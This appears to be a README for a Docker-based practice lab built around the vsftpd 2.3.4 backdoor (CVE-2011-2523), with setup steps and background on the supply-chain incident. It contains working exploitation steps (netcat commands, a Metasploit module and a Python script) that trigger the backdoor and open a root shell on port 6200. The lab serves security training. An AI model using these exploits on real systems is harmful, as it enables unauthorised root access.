# vsftpd 2.3.4 Backdoor Exploitation Lab

## 🎯 Overview
A fully functional web-based cybersecurity lab for practicing the exploitation of the vsftpd 2.3.4 backdoor vulnerability (CVE-2011-2523). This lab provides a safe, isolated environment to learn about this famous backdoor that was maliciously inserted into the official vsftpd download.

## 🚨 Security Warning
**FOR EDUCATIONAL PURPOSES ONLY**  
This lab contains intentionally vulnerable software. Never deploy on production networks or expose to the internet.

## ✨ Features
- **Web-based Control Panel**: Modern, responsive interface to manage the lab
- **Docker Container Isolation**: Vulnerable service runs in isolated container
- **Real-time Status**: Live monitoring of container and service status
- **One-Click Deployment**: Easy deployment of vulnerable targets
- **IP Display**: Automatic display of target IP for exploitation
- **Metasploit Compatible**: Works with standard Metasploit modules
- **Manual Exploitation Support**: Practice manual exploitation techniques

## 📋 Prerequisites
- Docker Desktop installed and running
- Node.js 14+ and npm
- Kali Linux or any penetration testing distribution (for exploitation)
- Basic understanding of FTP protocol
- Metasploit Framework (optional)

## 🚀 Quick Start

### 1. Clone/Navigate to the Lab Directory
```bash
cd vsftpd-lab
```

### 2. Install Dependencies
```bash
cd backend
npm install
cd ..
```

### 3. Build the Vulnerable Docker Image
```bash
cd docker
docker build -t vsftpd-vulnerable:2.3.4 .
cd ..
```

### 4. Start the Lab Server
```bash
cd backend
npm start
```

### 5. Access the Lab Interface
Open your browser and navigate to:
```
http://localhost:3001
```

### 6. Deploy Target and Exploit
1. Click "DEPLOY VULNERABLE TARGET" in the web interface
2. Copy the displayed IP address
3. From Kali Linux, exploit the target

## 🔧 Exploitation Methods

### Method 1: Manual Exploitation
```bash
# Connect to FTP service
ftp <TARGET_IP>
# or
nc <TARGET_IP> 21

# Trigger backdoor with username ending in :)
USER test:)
PASS anything

# Connect to backdoor shell on port 6200
nc <TARGET_IP> 6200
```

### Method 2: Using Metasploit
```bash
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOST <TARGET_IP>
exploit
```

### Method 3: Python Script
```python
import socket
import time

target = "<TARGET_IP>"

# Trigger backdoor
s = socket.socket()
s.connect((target, 21))
s.recv(1024)
s.send(b"USER backdoor:)\r\n")
s.recv(1024)
s.send(b"PASS x\r\n")
s.close()

time.sleep(2)

# Connect to backdoor
s = socket.socket()
s.connect((target, 6200))
# Now you have a shell
```

## 📁 Project Structure
```
vsftpd-lab/
├── docker/                 # Docker configuration
│   ├── Dockerfile         # Vulnerable container definition
│   ├── vsftpd.conf       # vsftpd configuration
│   └── build.sh          # Build helper script
├── web/                   # Web interface
│   ├── index.html        # Main HTML page
│   ├── style.css         # Styling
│   └── script.js         # Frontend JavaScript
├── backend/              # Backend server
│   ├── server.js         # Express server for Docker management
│   └── package.json      # Node.js dependencies
└── README.md             # This file
```

## 🛠️ Technical Details

### Vulnerability Information
- **CVE**: CVE-2011-2523
- **CVSS Score**: 10.0 (Critical)
- **Discovered**: July 3, 2011
- **Affected Version**: vsftpd 2.3.4
- **Backdoor Trigger**: Username ending with `:)`
- **Backdoor Port**: 6200/tcp
- **Access Level**: Root shell

### How It Works
1. The backdoor was maliciously added to the vsftpd 2.3.4 source code
2. When a user logs in with a username ending in `:)`, the backdoor is triggered
3. The backdoor opens a listening shell on port 6200
4. Anyone can connect to port 6200 and get root access

## 🔍 Learning Objectives
- Understanding supply chain attacks
- Practicing FTP service exploitation
- Learning about backdoor mechanisms
- Using Metasploit Framework
- Manual exploitation techniques
- Network service security

## 🐛 Troubleshooting

### Docker Issues
```bash
# Check if Docker is running
docker info

# List running containers
docker ps

# View container logs
docker logs vsftpd-lab-<id>

# Rebuild image if needed
docker build -t vsftpd-vulnerable:2.3.4 ./docker
```

### Backend Server Issues
```bash
# Check if port 3001 is available
netstat -an | grep 3001

# View server logs
cd backend
npm start

# Use different port if needed
PORT=3002 npm start
```

### Exploitation Issues
- Ensure target container is running
- Check firewall settings
- Verify network connectivity
- Try both manual and automated methods

## 📚 Additional Resources
- [CVE-2011-2523 Details](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2011-2523)
- [Metasploit Module Documentation](https://www.rapid7.com/db/modules/exploit/unix/ftp/vsftpd_234_backdoor/)
- [vsftpd Official Statement](https://security.appspot.com/vsftpd.html)
- [NIST NVD Entry](https://nvd.nist.gov/vuln/detail/CVE-2011-2523)

## 🤝 Contributing
Feel free to submit issues, fork the repository, and create pull requests for any improvements.

## 📄 License
This project is for educational purposes only. Use at your own risk.

## ⚖️ Legal Disclaimer
This lab is designed for educational and authorized security testing only. Users are responsible for complying with all applicable laws and regulations. Never use these techniques on systems you don't own or without explicit permission.

## 🎓 Educational Use
This lab is ideal for:
- Cybersecurity students
- Penetration testing practice
- Security awareness training
- CTF preparation
- Understanding historical vulnerabilities

---

**Remember**: Always practice responsible security testing and respect ethical boundaries.
